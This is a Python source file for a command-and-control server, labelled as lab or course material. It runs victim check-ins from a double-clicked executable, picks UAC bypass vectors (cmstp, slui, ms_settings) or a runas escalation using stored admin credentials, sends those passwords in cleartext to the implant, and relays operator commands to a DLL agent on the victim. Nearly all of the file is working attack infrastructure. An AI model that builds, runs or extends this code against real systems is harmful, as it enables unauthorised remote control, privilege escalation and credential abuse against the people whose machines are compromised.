"""
C2 Server — Main entry point

Protocol (newline-delimited JSON):
  Auth (operator): {"token": "<t>"}                       → {"status":"ok",...}
  Auth (agent):    {"token": "<t>", "role": "agent"}      → {"status":"ok",...}
  Operator cmd:    {"module": "<m>", "payload": {...}}     → response JSON
  Agent push:      {"event": "<e>", ...}                  → (broadcast to operators)

For educational/lab use only.
"""

import argparse
import json
import logging
import os
import queue
import signal
import socket
import ssl
import time
import sys
import threading
from typing import Any
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
from modules.ssh_module      import SSHModule
from modules.rdp_module      import RDPModule
from modules.registry_module import RegistryModule
from modules.activity_module import ActivityModule

# ── Logging ───────────────────────────────────────────────────────────
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.StreamHandler(sys.stdout),
        logging.FileHandler(os.path.join(os.path.dirname(os.path.abspath(__file__)), "c2_server.log"), encoding="utf-8"),
    ],
)
log = logging.getLogger("c2_server")

# ── BOOT: victim one-double-click check-ins ───────────────────────────
# A victim-side exe authenticates with role="boot" and its collected facts
# IN THE AUTH FRAME. The server (attacker host) decides the UAC vector:
# operators get a victim_checkin event and may answer within
# BOOT_DECIDE_WINDOW seconds via the boot module's "decide" action; if
# nobody answers, the SAME attacker-host matrix (agent/uac_vector_matrix.py
# — pure data, no implant logic) auto-decides. The decision travels back on
# the boot socket; the exe just executes whatever the attacker side chose.
import itertools
import importlib.util

_BOOT_LOCK = threading.Lock()
_BOOT_PENDING: dict[int, dict] = {}     # victim_id -> {event, operator, facts, auto}
_BOOT_SEQ = itertools.count(1)
from collections import deque
_BOOT_HISTORY: deque = deque(maxlen=50)  # completed check-ins w/ decisions
BOOT_DECIDE_WINDOW = float(os.environ.get("BOOT_DECIDE_WINDOW", "20"))

# ── CRED: operator-supplied admin credentials for vector=runas (T1078) ─
# IN-MEMORY ONLY: never written to disk, never logged, redacted in every
# list view (label/user/domain + sha-8 fingerprint only). They travel to
# the victim ONLY inside a runas decision frame — this lab's cleartext
# LAN warning applies (the whole C2 runs unencrypted by course design).
_CREDS: dict[str, dict] = {}
_CREDS_LOCK = threading.Lock()


def _load_matrix():
    """Operator-side brain, reused server-side for the auto fallback — the
    implant NEVER decides. Loaded by path so server.py keeps its cwd rules."""
    path = Path(__file__).resolve().parent.parent / "agent" / "uac_vector_matrix.py"
    try:
        spec = importlib.util.spec_from_file_location("uac_vector_matrix", str(path))
        if spec is None or spec.loader is None:
            raise RuntimeError("cannot import agent/uac_vector_matrix.py")
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        log.info("Boot vector matrix loaded from %s", path.name)
        return mod
    except Exception as exc:                       # pragma: no cover
        log.warning("Boot matrix unavailable: %s", exc)
        return None


_UVM = _load_matrix()


class BootModule:
    """Server-side module for the operator's answer to a check-in.
    Actions: decide {victim_id, vector}, pending {}."""
    name = "boot"

    def handle(self, p: dict) -> dict:
        action = p.get("action")
        if action == "decide":
            try:
                vid = int(p.get("victim_id", -1))
            except (TypeError, ValueError):
                return {"status": "error", "message": "victim_id (int) required"}
            vec = str(p.get("vector", ""))
            if vec not in ("cmstp", "slui", "ms_settings", "direct", "standard",
                           "runas", "none", "auto"):
                return {"status": "error",
                        "message": f"vector must be cmstp|slui|ms_settings|direct|standard|runas|none|auto, got {vec!r}"}
            cred_label = str(p.get("cred") or "").strip() or None
            if vec == "runas":
                with _CREDS_LOCK:
                    if not _CREDS:
                        return {"status": "error",
                                "message": "no credentials registered — add one via "
                                           "module 'cred' (action=add) first"}
                    if cred_label and cred_label not in _CREDS:
                        return {"status": "error",
                                "message": f"unknown credential label {cred_label!r}; "
                                           f"known: {sorted(_CREDS)}"}
            with _BOOT_LOCK:
                ent = _BOOT_PENDING.get(vid)
                if ent is None:
                    return {"status": "error",
                            "message": f"no pending check-in for victim_id {vid} "
                                       "(window already closed?)"}
                ent["operator"] = vec
                if cred_label:
                    ent["operator_cred"] = cred_label
            ent["event"].set()
            log.info("Operator decision: victim %s -> %s", vid, vec)
            return {"status": "ok",
                    "message": f"decision {vec!r} queued for victim {vid}"}
        if action == "pending":
            with _BOOT_LOCK:
                rows = [{"victim_id": vid, "auto_vector": e.get("auto"),
                         "peer": e.get("peer"), "decided_operator": e.get("operator")}
                        for vid, e in _BOOT_PENDING.items()]
            return {"status": "ok", "pending": rows, "history": [
                {k: v for k, v in r.items() if k != "facts"}
                for r in list(_BOOT_HISTORY)[:10]]}
        if action == "history":
            rows = [dict(r) for r in _BOOT_HISTORY]
            if not p.get("facts"):
                for r in rows:
                    r.pop("facts", None)
            return {"status": "ok", "history": rows}
        return {"status": "error", "message": f"boot: unknown action {action!r}"}


# ── Module registry (server-side Python implementations) ──────────────
# All four can answer locally, but dispatch PREFERS the live DLL agent on
# the victim (dll.cpp implements registry/activity/pivot/... under the same
# names). Routing rules (see _handle_line):
#   default            → relay to the connected agent (victim data)
#   "where":"server"   → force the server-side module below (operator host)
#   no agent connected → server-side fallback, result carries a loud note
class CredModule:
    """Attacker-side credential vault (memory-only) for vector=runas.
    Passwords never appear in any reply or log: list shows label/user/
    domain + a sha256-8 fingerprint to prove which cred a frame used."""

    def handle(self, p: dict) -> dict:
        action = p.get("action")
        if action == "add":
            label = str(p.get("label") or "").strip()
            user  = str(p.get("user") or "").strip()
            pw    = str(p.get("password") or "")
            dom   = str(p.get("domain") or "").strip()
            if not label or not user or not pw:
                return {"status": "error",
                        "message": "add needs {label, user, password[, domain]}"}
            import hashlib
            with _CREDS_LOCK:
                _CREDS[label] = {"user": user, "domain": dom, "password": pw,
                                 "fp": hashlib.sha256(pw.encode()).hexdigest()[:8]}
            log.info("Credential %r registered (user=%r domain=%r) — memory-only",
                     label, user, dom or "-")
            return {"status": "ok",
                    "message": f"credential {label!r} stored (in memory)",
                    "count": len(_CREDS)}
        if action == "list":
            import hashlib
            with _CREDS_LOCK:
                rows = [{"label": k, "user": v["user"], "domain": v["domain"],
                         "fingerprint": v["fp"]} for k, v in _CREDS.items()]
            return {"status": "ok", "credentials": rows}
        if action == "delete":
            label = str(p.get("label") or "").strip()
            with _CREDS_LOCK:
                if label in _CREDS:
                    _CREDS.pop(label)
                    return {"status": "ok", "message": f"credential {label!r} wiped"}
            return {"status": "error", "message": f"no credential {label!r}"}
        return {"status": "error",
                "message": "cred action must be add|list|delete"}


MODULES: dict[str, Any] = {
    "ssh":      SSHModule(),
    "rdp":      RDPModule(),
    "registry": RegistryModule(),
    "activity": ActivityModule(),
    "boot":     BootModule(),     # operator answers to victim check-ins (always server-side)
    "cred":     CredModule(),     # attacker-side vault for runas (never relayed)
}

# ── Auth token ────────────────────────────────────────────────────────
_AUTH_TOKEN: str = os.environ.get("C2_AUTH_TOKEN", "changeme")

# ── Global connection registries ──────────────────────────────────────
# Operators: receive push events; Agents: send push events + take commands
_operators_lock = threading.Lock()
_operators: set["ClientHandler"] = set()

_agents_lock = threading.Lock()
_agents: set["ClientHandler"] = set()


def agent_connected() -> bool:
    """True while at least one DLL agent holds a live session."""
    with _agents_lock:
        return bool(_agents)


def relay_to_agent(cmd: dict, timeout: float = 30.0,
                   target: str | None = None) -> dict:
    """Forward a command to a connected DLL agent and return its response.

    target: optional "ip:port" peer string. If omitted, uses the first agent.
    """
    with _agents_lock:
        agents = list(_agents)
    if not agents:
        return {"status": "error",
                "message": "No agent connected — is the DLL running on the target?"}
    if target:
        match = [a for a in agents if f"{a.addr[0]}:{a.addr[1]}" == target]
        if not match:
            peers = [f"{a.addr[0]}:{a.addr[1]}" for a in agents]
            return {"status": "error",
                    "message": f"No agent with target={target!r}. "
                               f"Connected: {peers}"}
        agent = match[0]
    else:
        agent = agents[0]
    return agent.forward(cmd, timeout=timeout)


# ──────────────────────────────────────────────────────────────────────
# Connection handler
# ──────────────────────────────────────────────────────────────────────

class ClientHandler(threading.Thread):
    """Handles one operator OR agent connection in its own thread."""

    def __init__(self, conn: socket.socket, addr: tuple):
        super().__init__(daemon=True)
        self.conn   = conn
        self.addr   = addr
        self.authed = False
        self.role   = "operator"
        self._send_lock   = threading.Lock()
        # For relaying: server puts a Queue here when forwarding to this agent;
        # the recv loop puts the agent's response into it.
        self._pending_resp: queue.Queue | None = None
        self._pending_lock = threading.Lock()

    # ------------------------------------------------------------------
    def run(self):
        peer = f"{self.addr[0]}:{self.addr[1]}"
        log.info("New connection from %s", peer)
        try:
            self._loop()
        except (ConnectionResetError, BrokenPipeError):
            log.info("Connection closed by %s", peer)
        except Exception as exc:
            log.exception("Unhandled error for %s: %s", peer, exc)
        finally:
            self._unregister()
            try:
                self.conn.close()
            except OSError:
                pass
            log.info("Disconnected: %s [role=%s]", peer, self.role)

    # ------------------------------------------------------------------
    def _loop(self):
        buf = b""
        while True:
            chunk = self.conn.recv(4096)
            if not chunk:
                break
            buf += chunk
            if len(buf) > 1_048_576:
                log.warning("Buffer size limit exceeded for %s:%s — closing connection",
                            *self.addr)
                break

            while b"\n" in buf:
                line, buf = buf.split(b"\n", 1)
                if not line.strip():
                    continue
                self._handle_line(line)

    # ------------------------------------------------------------------
    def _register(self):
        if self.role == "operator":
            with _operators_lock:
                _operators.add(self)
        elif self.role == "agent":
            # "boot" check-ins register in neither pool: they are one-shot.
            with _agents_lock:
                _agents.add(self)

    def _unregister(self):
        with _operators_lock:
            _operators.discard(self)
        with _agents_lock:
            _agents.discard(self)
        if self.role == "agent" and getattr(self, "authed", False):
            self._broadcast_to_operators({
                "event":   "agent_left",
                "peer":    f"{self.addr[0]}:{self.addr[1]}",
                "message": f"Agent {self.addr[0]}:{self.addr[1]} disconnected",
            })

    # ------------------------------------------------------------------
    def forward(self, cmd: dict, timeout: float = 30.0) -> dict:
        """
        Send a JSON command to this agent and block until its response arrives.
        Thread-safe; sequential (one command at a time per agent).
        """
        q: queue.Queue = queue.Queue()
        with self._pending_lock:
            self._pending_resp = q
        try:
            self._send(cmd)
            return q.get(timeout=timeout)
        except queue.Empty:
            return {"status": "error", "message": "Agent timed out"}
        finally:
            with self._pending_lock:
                self._pending_resp = None

    # ------------------------------------------------------------------
    def _boot_checkin(self, msg: dict):
        """A victim double-clicked the collector exe. Score its facts with
        the attacker-host matrix, ask the humans (20 s window), and send the
        chosen vector back — the exe executes exactly our decision."""
        facts = msg.get("facts") if isinstance(msg.get("facts"), dict) else {}
        auto, regime = "none", "matrix_unavailable"
        if _UVM is not None:
            try:
                res   = _UVM.assess(facts)
                regime = str(res.get("regime", "?"))
                v      = res.get("verdict")
                auto   = str(v["vector"]) if v else "none"
            except Exception as exc:
                log.warning("boot matrix assess failed: %s", exc)
                auto, regime = "none", "matrix_error"
        if regime == "not_admin":
            # Policy: a standard victim STILL gets a working foothold.
            # If the operator has registered credentials, doctrine says
            # SPEND THEM AT CLICK TIME (T1078 runas): the implant wakes
            # up an admin, and its auto-chain carries it on to SYSTEM.
            with _CREDS_LOCK:
                has_creds = bool(_CREDS)
            auto = "runas" if has_creds else "standard"
        elif regime in ("already_elevated", "uac_disabled"):
            # Nothing to bypass — the rights are already there. Install and
            # spawn directly: the agent comes up at FULL rights the second
            # the victim clicks, no prompt anywhere.
            auto = "direct"
        elif regime == "administrator_protection":
            # AP=2 kills auto-elevation PoCs, not the foothold: deliver at
            # user rights now; elevation is a separate deliberate decision.
            auto = "standard"
        with _BOOT_LOCK:
            vid = next(_BOOT_SEQ)
            entry = {"event": threading.Event(), "operator": None,
                     "operator_cred": None,
                     "facts": facts, "auto": auto,
                     "peer": f"{self.addr[0]}:{self.addr[1]}"}
            _BOOT_PENDING[vid] = entry
        self._broadcast_to_operators({
            "event": "victim_checkin", "victim_id": vid,
            "peer": entry["peer"], "regime": regime, "auto_vector": auto,
            "window_s": BOOT_DECIDE_WINDOW, "facts": facts,
            "message": f"Victim check-in #{vid} from {entry['peer']} "
                       f"(regime {regime}, auto {auto}) — decide within "
                       f"{BOOT_DECIDE_WINDOW:.0f}s or the matrix decides",
        })
        peer, window = self.addr, BOOT_DECIDE_WINDOW
        log.info("Victim check-in #%s from %s:%s auto=%s (window %.0fs)",
                 vid, *peer, auto, window)
        answered = entry["event"].wait(window)
        with _BOOT_LOCK:
            _BOOT_PENDING.pop(vid, None)
        op = entry["operator"]
        if answered and op not in (None, "auto"):
            vector, source = op, "operator"
        else:
            vector, source = auto, "matrix_auto"
        # runas: resolve the credential FRAME for the reply (label picked by
        # the operator, or the sole registered cred). No cred → honest
        # downgrade to the standard foothold; never invent rights.
        cred_frame = None
        cred_label = None
        if vector == "runas":
            with _CREDS_LOCK:
                want = entry.get("operator_cred") or (
                    next(iter(_CREDS)) if len(_CREDS) == 1 else None)
                if want is None and _CREDS:
                    want = sorted(_CREDS)[0]
                row = _CREDS.get(want) if want else None
            if row:
                cred_label = want
                cred_frame = {"user": row["user"], "domain": row["domain"],
                              "password": row["password"]}
            else:
                vector, source = "standard", "matrix_auto_no_cred"
        _BOOT_HISTORY.appendleft({
            "victim_id": vid, "peer": entry["peer"], "regime": regime,
            "auto": auto, "operator": op, "vector": vector, "source": source,
            "cred": cred_label,
            "ts": time.strftime("%Y-%m-%d %H:%M:%S"), "facts": facts,
        })
        # Every check-in ends VISIBLY on the operator console — including
        # "none" (nothing will be installed): the decision itself is news.
        self._broadcast_to_operators({
            "event": "victim_decision_sent", "victim_id": vid,
            "peer": entry["peer"], "vector": vector, "source": source,
            "message": f"Check-in #{vid}: decision sent to victim — "
                       + ("no PoC (install aborted)" if vector == "none"
                          else f"PoC = {vector}"
                               + (f" (credential '{cred_label}')" if cred_label else "")),
        })
        log.info("Decision sent: victim %s -> %s (%s%s)", vid, vector, source,
                 f" cred={cred_label}" if cred_label else "")
        reply = {"status": "ok", "vector": vector, "source": source,
                 "victim_id": vid}
        if cred_frame:
            reply["cred"] = cred_frame
        self._send(reply)

    # ------------------------------------------------------------------
    def _handle_line(self, raw: bytes):
        try:
            msg = json.loads(raw.decode("utf-8"))
        except (json.JSONDecodeError, UnicodeDecodeError) as exc:
            self._send({"status": "error", "message": f"Invalid JSON: {exc}"})
            return

        # ── Auth ───────────────────────────────────────────────────────
        if not self.authed:
            token = msg.get("token", "")
            if token != _AUTH_TOKEN:
                log.warning("Auth failure from %s:%s", *self.addr)
                self._send({"status": "error", "message": "Authentication failed"})
                return
            self.role   = msg.get("role", "operator")
            self.authed = True
            if self.role == "boot":
                # One-double-click victim flow: facts rode in on the auth
                # frame; the SINGLE reply this socket gets is the decision.
                self._boot_checkin(msg)
                return
            self._register()
            if self.role == "agent":
                # Tell every operator a target just arrived — closes the
                # "agent connected but nobody notices" gap.
                self._broadcast_to_operators({
                    "event":   "agent_joined",
                    "peer":    f"{self.addr[0]}:{self.addr[1]}",
                    "message": f"New agent connected from {self.addr[0]}:{self.addr[1]}",
                })
            if self.role == "agent" and msg.get("installed"):
                # Proof-of-PoC: the installer-stamped note rode in on the
                # agent auth frame — notify operators WHICH vector actually
                # ran, linked back to the check-in that ordered it.
                note = msg["installed"]
                if isinstance(note, str):
                    try:
                        note = json.loads(note)
                    except Exception:
                        note = {"vector": note}
                src_ip = self.addr[0]
                link = next((h for h in _BOOT_HISTORY
                             if str(h.get("peer", "")).startswith(src_ip)), None)
                self._broadcast_to_operators({
                    "event": "victim_installed",
                    "peer": f"{src_ip}:{self.addr[1]}",
                    "vector": note.get("vector", "?"),
                    "runkey": note.get("runkey"),
                    "victim_id": link["victim_id"] if link else None,
                    "decision_source": link["source"] if link else None,
                    "message": f"PoC USED on {src_ip}: {note.get('vector', '?')}"
                               + (f" (check-in #{link['victim_id']}, decided by {link['source']})"
                                  if link else ""),
                })
                log.info("victim_installed: %s:%s vector=%s", *self.addr,
                         note.get("vector"))
            log.info("Authenticated: %s:%s  role=%s", *self.addr, self.role)
            self._send({"status": "ok", "message": f"Authenticated as {self.role}"})
            if self.role == "operator":
                # Late-joining operators: tell them which agents are ALREADY
                # on the hook, so victim identity doesn't depend on having
                # witnessed the agent_joined moment.
                with _agents_lock:
                    peers = [f"{h.addr[0]}:{h.addr[1]}" for h in _agents]
                self._send({"event": "agent_snapshot", "peers": peers})
            return

        # ── Agent: push event → broadcast; command response → pending queue ──
        if self.role == "agent":
            if "event" in msg:
                log.info("Push event %r from agent %s:%s",
                         msg.get("event"), *self.addr)
                self._broadcast_to_operators(msg)
            else:
                # This is a response to a relayed command
                with self._pending_lock:
                    q = self._pending_resp
                if q:
                    q.put(msg)
                else:
                    log.warning("Unexpected agent response (no pending relay): %s",
                                str(msg)[:120])
            return

        # ── Operator: module command ───────────────────────────────────
        module_name = msg.get("module", "")
        payload     = msg.get("payload", {})
        module      = MODULES.get(module_name)

        def _run_local() -> dict:
            try:
                return module.handle(payload)
            except Exception as exc:
                log.exception("Module %r raised: %s", module_name, exc)
                return {"status": "error", "message": str(exc)}

        # "where": "server" forces execution on this host (C2 operator machine),
        # bypassing relay to the agent even when one is connected.
        if msg.get("where") == "server":
            # Explicit opt-in: answer from this (operator) host even with a
            # live target agent connected.
            if module is None:
                result = {"status": "error",
                          "message": f"No server-side module {module_name!r}. "
                                     f"Available: {list(MODULES)}"}
            else:
                log.info("Dispatch module=%r action=%r (server-side, requested) by %s:%s",
                         module_name, payload.get("action"), *self.addr)
                result = _run_local()
        elif module_name == "boot":
            # Boot decisions are ATTACKER-side by design — never relayed.
            log.info("Dispatch module='boot' action=%r (server-side decision "
                     "plane) by %s:%s", payload.get("action"), *self.addr)
            result = _run_local()
        elif module_name == "cred":
            # The vault lives on the attacker host ONLY — never relayed.
            log.info("Dispatch module='cred' action=%r (server-side vault) "
                     "by %s:%s", payload.get("action"), *self.addr)
            result = _run_local()
        elif agent_connected():
            # Default: the target answers. Victim data beats host data.
            log.info("Relay module=%r action=%r → agent",
                     module_name, payload.get("action"))
            result = relay_to_agent({"module": module_name, "payload": payload})
        elif module is not None:
            # Offline fallback: same module runs locally, clearly labelled.
            log.info("Dispatch module=%r action=%r (server-side, offline fallback) by %s:%s",
                     module_name, payload.get("action"), *self.addr)
            result = _run_local()
            if isinstance(result, dict) and result.get("status") == "ok":
                result.setdefault("note", "EXECUTED ON THE C2 SERVER HOST — "
                            "no target agent is connected; data is NOT from the victim.")
        else:
            result = {"status": "error",
                      "message": f"Unknown module {module_name!r} and no agent "
                                 f"connected. Server-side modules: {list(MODULES)}"}

        self._send(result)

    # ------------------------------------------------------------------
    @staticmethod
    def _broadcast_to_operators(data: dict):
        """Forward a push event to every connected operator."""
        with _operators_lock:
            targets = list(_operators)
        dead = []
        for op in targets:
            try:
                op._send(data)
            except OSError:
                dead.append(op)
        if dead:
            with _operators_lock:
                for op in dead:
                    _operators.discard(op)

    # ------------------------------------------------------------------
    def _send(self, data: dict):
        raw = (json.dumps(data) + "\n").encode("utf-8")
        with self._send_lock:
            self.conn.sendall(raw)


# ──────────────────────────────────────────────────────────────────────
# Server
# ──────────────────────────────────────────────────────────────────────

class C2Server:
    def __init__(
        self,
        host: str   = "0.0.0.0",
        port: int   = 4444,
        certfile: str | None = None,
        keyfile:  str | None = None,
    ):
        self.host     = host
        self.port     = port
        self.certfile = certfile
        self.keyfile  = keyfile
        self._use_ssl = bool(certfile and keyfile)
        self._server_sock: socket.socket | None = None

    def start(self):
        raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        raw.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        raw.bind((self.host, self.port))
        raw.listen(32)

        if self._use_ssl:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ctx.load_cert_chain(certfile=self.certfile, keyfile=self.keyfile)
            self._server_sock = ctx.wrap_socket(raw, server_side=True)
            log.info("C2 server (TLS) listening on %s:%d", self.host, self.port)
        else:
            self._server_sock = raw
            log.warning(
                "C2 server (NO TLS) on %s:%d — use --certfile/--keyfile in production!",
                self.host, self.port,
            )

        log.info("Loaded modules: %s", list(MODULES.keys()))
        log.info("Auth token env: C2_AUTH_TOKEN  (current value hidden)")
        self._accept_loop()

    def _accept_loop(self):
        assert self._server_sock is not None
        signal.signal(signal.SIGTERM, lambda s, f: (_ for _ in ()).throw(KeyboardInterrupt))
        try:
            while True:
                conn, addr = self._server_sock.accept()
                ClientHandler(conn, addr).start()
        except KeyboardInterrupt:
            log.info("Shutting down.")
        finally:
            self._server_sock.close()


# ──────────────────────────────────────────────────────────────────────
# Entry point
# ──────────────────────────────────────────────────────────────────────

def parse_args():
    p = argparse.ArgumentParser(
        description="Educational C2 Server — for lab/course use only."
    )
    p.add_argument("--host",     default="0.0.0.0")
    p.add_argument("--port",     type=int, default=4444)
    p.add_argument("--certfile", default=None)
    p.add_argument("--keyfile",  default=None)
    p.add_argument("--token",    default=None,
                   help="Auth token (overrides C2_AUTH_TOKEN env var)")
    return p.parse_args()


if __name__ == "__main__":
    args = parse_args()
    if args.token:
        _AUTH_TOKEN = args.token

    C2Server(
        host     = args.host,
        port     = args.port,
        certfile = args.certfile,
        keyfile  = args.keyfile,
    ).start()
